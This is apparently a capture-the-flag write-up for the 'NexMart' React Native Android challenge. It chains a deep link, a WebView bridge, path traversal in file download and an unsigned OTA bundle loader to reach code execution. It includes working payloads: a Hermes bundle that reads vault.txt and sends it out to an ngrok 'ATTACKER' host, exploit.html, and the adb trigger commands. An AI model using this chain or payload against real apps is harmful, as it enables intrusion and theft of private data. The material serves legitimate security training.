# NexMart — React Native Hermes OTA Hijack to RCE

## Challenge Overview

NexMart is a React Native retail application. The challenge states that all deep-link routing logic and business logic reside in a Hermes bytecode bundle. The objective is to chain multiple vulnerabilities to achieve Remote Code Execution (RCE) within the application's process and read the flag from internal storage.

| Property | Value |
|---|---|
| Package | `com.nexmart.shop` |
| Min SDK | 24 |
| Target SDK | 36 |
| Architecture | React Native |
| JavaScript Engine | Hermes (HBC v98) |
| Flag Format | `MHL{...}` |

**Dummy Flag:** `MHL{dummy_flag_replace_with_real_one}`

## Attack Chain Summary

```text
Deep link (nexmart://promo?url=...)
  |
  v
WebView loads attacker-controlled page
  |
  v
Injected JavaScript calls window.nexmartDownload(url, filename)
  |
  v
Native bridge sends {type:'nexmart_download', url, filename}
  |
  v
JavaScript handler calls RNFS.downloadFile({fromUrl, toFile})
  |
  v
Path traversal (../) writes arbitrary files into app private directory
  |
  v
Write ota_config.json + malicious Hermes bundle
  |
  v
App restart: MainApplication reads ota_config.json
  |
  v
DefaultReactHost loads attacker-controlled bundle
  |
  v
RCE: Read vault.txt and exfiltrate the flag
```

---

## Step 1 — Reconnaissance: Manifest & APK Structure

Extract the React Native bundle from the APK:

```bash
unzip -p nexmart-dummy.apk assets/index.android.bundle > index.android.bundle

file index.android.bundle
```

Expected output:

```text
Hermes JavaScript bytecode, version 98
```

### Key Manifest Findings

The following security-relevant configurations were identified:

- `MainActivity` is exported and configured with a `nexmart://` deep-link intent filter.
- `INTERNET` permission is enabled.
- `usesCleartextTraffic="true"` allows cleartext HTTP traffic.
- `WRITE_EXTERNAL_STORAGE` permission.
- `READ_EXTERNAL_STORAGE` permission.
- `SYSTEM_ALERT_WINDOW` permission.

The exported deep-link entry point is particularly interesting because it allows external applications to trigger the application's routing logic.

---

## Step 2 — Disassemble Hermes Bytecode (HBC v98)

The application uses Hermes bytecode version 98.

`hbctool` version 0.18 supports this bytecode version.

### 2.1 Install hbctool

```bash
pip install hbctool-cli --break-system-packages --force-reinstall
```

### 2.2 Disassemble the Bundle

```bash
hbctool disasm index.android.bundle ./hasm_out
```

### 2.3 Search for Interesting Strings

Search the extracted string table for relevant functionality:

```bash
grep -n "nexmart_download\|nexmart://\|RNFS\|DocumentDirectoryPath" hasm_out/string.json
```

### Findings

The following components and strings were identified:

- `nexmart_download`: Native bridge message type.
- `nexmart://`: Custom deep-link scheme.
- `RNFSManager`: React Native Filesystem native module.
- `RNFSDocumentDirectoryPath`: Filesystem directory reference.
- `window.nexmartDownload(url, filename)`: Injected JavaScript helper.

An important comment in the bundle indicated that `../` path components are forwarded as-is to the native layer.

This suggested a potential path traversal vulnerability in the download functionality.

### Tools Used

- `hbctool-cli`: Hermes bytecode disassembly.
- `hermit`: Cross-reference analysis and decompilation.
- `strings` / `grep`: Quick string extraction and searching.

---

## Step 3 — Native Analysis (apktool + Smali)

Decode the APK using apktool:

```bash
apktool d nexmart-dummy.apk -o apktool_out
```

### 3.1 OtaUpdateManager — The RCE Sink

The `MainApplication` initialization logic invokes:

```smali
invoke-static {v0}, Lcom/nexmart/shop/OtaUpdateManager;->getPendingBundlePath(Landroid/content/Context;)Ljava/lang/String;
```

The `getPendingBundlePath()` method performs the following operations:

1. Reads the configuration file:

   ```text
   /data/data/com.nexmart.shop/files/ota_config.json
   ```

2. Parses the JSON configuration.
3. Retrieves the value associated with the `KEY_BUNDLE_PATH` key.
4. Checks whether the specified file exists and is readable.
5. Returns the file path to the React Native runtime.

The returned path is subsequently used by `DefaultReactHost` as the JavaScript bundle.

**Security Finding:**

There is no signature or cryptographic hash verification of the OTA bundle before loading it.

Consequently, an attacker who can write an arbitrary file into the application's private directory can potentially replace the JavaScript bundle loaded during application startup.

### 3.2 VaultManager — Flag Storage

During application initialization, `onCreate()` invokes:

```java
VaultManager.initVault(context);
```

This method writes the challenge flag to:

```text
/data/data/com.nexmart.shop/files/vault.txt
```

**Security Findings:**

- The flag is stored in plaintext.
- No encryption is applied.
- The file is created only if it does not already exist.

This file becomes the target for the final payload.

### 3.3 RNFSManager.downloadFile — The File Write Primitive

The native download implementation processes the `toFile` parameter.

Relevant Smali operations:

```smali
new-instance v0, Ljava/io/File;

invoke-interface {v2, v4}, Lcom/facebook/react/bridge/ReadableMap;->getString(Ljava/lang/String;)Ljava/lang/String;

invoke-direct {v0, v5}, Ljava/io/File;-><init>(Ljava/lang/String;)V
```

The supplied `toFile` value is used without path sanitization.

As a result, relative path traversal sequences such as `../` can escape the intended download directory.

---

## Step 4 — Confirm Exploit Primitives

### 4.1 Deep Link Controls the WebView URL

Trigger the application's deep-link handler:

```bash
adb shell am start -a android.intent.action.VIEW \
  -d "nexmart://promo?url=https://attacker.example/exploit.html"
```

The application processes the deep link and loads the attacker-controlled page inside its WebView.

### 4.2 WebView → Native Bridge

The attacker-controlled page can communicate with the native application through the React Native WebView bridge.

Example JavaScript:

```javascript
window.ReactNativeWebView.postMessage(JSON.stringify({
  type: 'nexmart_download',
  url: 'https://attacker.example/file',
  filename: '../target'
}));
```

The JavaScript message handler processes the request and invokes:

```javascript
RNFS.downloadFile({
  fromUrl,
  toFile
});
```

The attacker-controlled filename is passed to the native filesystem functionality.

### 4.3 Confirm Path Traversal

Initially, test with:

```text
evil.bundle
```

The downloaded file is written to:

```text
files/downloads/evil.bundle
```

Next, test with:

```text
../evil.bundle
```

The file is written to:

```text
files/evil.bundle
```

**Finding:** The native layer does not sanitize the supplied filename, allowing directory traversal into the application's private files directory.

---

## Step 5 — Build the Malicious Hermes Bundle

The next step is to create a malicious React Native bundle that reads the challenge flag from the application's private storage.

### 5.1 Create a Minimal React Native Project

Initialize a new React Native project:

```bash
npx @react-native-community/cli init EvilApp --skip-install

cd EvilApp

npm install
```

### 5.2 Create the Payload (index.js)

The payload uses the native filesystem module to read `vault.txt` and sends its contents to an attacker-controlled endpoint.

```javascript
import React from 'react';
import { View, NativeModules } from 'react-native';

NativeModules.RNFSManager.readFile(
  '/data/data/com.nexmart.shop/files/vault.txt',
  'utf8'
).then(function(content) {
  fetch(
    'https://ATTACKER.ngrok-free.app/flag?d=' +
    encodeURIComponent(content)
  );
}).catch(function(e) {
  fetch(
    'https://ATTACKER.ngrok-free.app/err?m=' +
    encodeURIComponent(String(e))
  );
});

const App = function() {
  return React.createElement(View);
};

export default App;
```

### 5.3 Bundle with Metro (Critical Step)

First, generate the React Native JavaScript bundle using Metro:

```bash
npx react-native bundle \
  --platform android \
  --dev false \
  --entry-file index.js \
  --bundle-output /tmp/evil.jsbundle \
  --assets-dest /tmp/evil-assets
```

**Why is Metro required first?**

Running `hermesc` directly against standalone JavaScript produces a standalone script rather than a properly packaged React Native bundle.

The React Native Hermes runtime does not provide a global `require` implementation by default. Instead, React Native relies on Metro's module system, including the `__d` and `__r` module wrappers.

Compiling standalone JavaScript directly can result in the following runtime error:

```text
[runtime not ready]: ReferenceError: Property 'require' doesn't exist
```

Therefore, the correct workflow is:

1. Generate the React Native bundle using Metro.
2. Compile the generated JavaScript bundle into Hermes bytecode.
3. Verify that the resulting bundle contains the Metro module wrappers.

### 5.4 Compile to Hermes Bytecode (HBC v98)

Compile the Metro-generated bundle using the Hermes compiler:

```bash
~/hermes-tool/node_modules/hermes-compiler/hermesc/linux64-bin/hermesc \
  -emit-binary \
  -out evil.bundle \
  /tmp/evil.jsbundle
```

Verify the resulting file:

```bash
file evil.bundle
```

Expected output:

```text
Hermes JavaScript bytecode, version 98
```

### 5.5 Verify Metro Wrapping

Disassemble the generated bundle:

```bash
hbctool disasm evil.bundle ./evil_check
```

Search for Metro module wrappers:

```bash
grep -c "__d\|__r" ./evil_check/instruction.hasm
```

Expected output:

```text
354
```

A non-zero result confirms that the Metro module wrappers are present.

---

## Step 6 — Deliver the Payload

Two files are required:

- `evil.bundle`: Malicious Hermes bytecode.
- `ota_config.json`: OTA configuration pointing to the malicious bundle.

### 6.1 Create ota_config.json

Create the configuration file:

```json
{
  "KEY_BUNDLE_PATH": "/data/data/com.nexmart.shop/files/evil.bundle"
}
```

**Important:** The JSON key must be `KEY_BUNDLE_PATH`.

This key was confirmed through the `getPendingBundlePath()` implementation and the working exploit.

Using an incorrect key such as `bundlePath` causes the method to return `null`, resulting in the application falling back to its original bundled JavaScript.

### 6.2 Create exploit.html

Create an HTML page that triggers the native download functionality for both files.

```html
<!DOCTYPE html>
<html>
<body>

<script>
var BASE = 'https://ATTACKER.ngrok-free.app';

function send(fname) {
  var msg = JSON.stringify({
    type: 'nexmart_download',
    url: BASE + '/' + fname,
    filename: '../' + fname
  });

  if (
    window.ReactNativeWebView &&
    window.ReactNativeWebView.postMessage
  ) {
    window.ReactNativeWebView.postMessage(msg);
  }

  if (window.nexmartDownload) {
    window.nexmartDownload(
      BASE + '/' + fname,
      '../' + fname
    );
  }
}

send('evil.bundle');
send('ota_config.json');

</script>

</body>
</html>
```

### 6.3 Host the Payload and Create a Tunnel

Navigate to the payload directory:

```bash
cd ~/nexmart_payload
```

Start a local HTTP server:

```bash
python3 -m http.server 8888
```

In another terminal, expose the server through ngrok:

```bash
ngrok http 8888
```

Take note of the generated forwarding URL.

Update the `BASE` variable in `exploit.html` to use the ngrok URL.

### 6.4 Trigger the Exploit

Launch the application through the malicious deep link:

```bash
adb shell am start -a android.intent.action.VIEW \
  -d "nexmart://promo?url=https://ATTACKER.ngrok-free.app/exploit.html"
```

The WebView loads the attacker-controlled HTML page, which triggers the native download functionality.

### 6.5 Verify File Placement

Check the application's private files directory:

```bash
adb shell run-as com.nexmart.shop \
  ls -la /data/data/com.nexmart.shop/files/
```

Expected files:

```text
evil.bundle
ota_config.json
vault.txt
```

At this stage, both the malicious Hermes bundle and OTA configuration should be present in the application's private storage.

---

## Step 7 — Trigger RCE and Exfiltrate the Flag

With the malicious bundle and OTA configuration in place, restart the application to trigger the OTA loading mechanism.

### 7.1 Force Stop the Application

```bash
adb shell am force-stop com.nexmart.shop
```

Launch the application again:

```bash
adb shell monkey -p com.nexmart.shop 1
```

### 7.2 Execution Flow

During application startup, the following sequence occurs:

```text
MainApplication
    |
    v
OtaUpdateManager.getPendingBundlePath()
    |
    v
Read ota_config.json
    |
    v
Retrieve KEY_BUNDLE_PATH
    |
    v
Load evil.bundle through DefaultReactHost
    |
    v
Execute malicious React Native JavaScript
    |
    v
RNFSManager.readFile(vault.txt)
    |
    v
Send flag to attacker-controlled endpoint
```

### 7.3 Retrieve the Flag

Check the ngrok request logs for an incoming request similar to:

```text
GET /flag?d=MHL%7B...%7D
```

The `d` parameter contains the URL-encoded flag.

URL-decode the parameter to retrieve the original flag:

```text
MHL{...}
```

---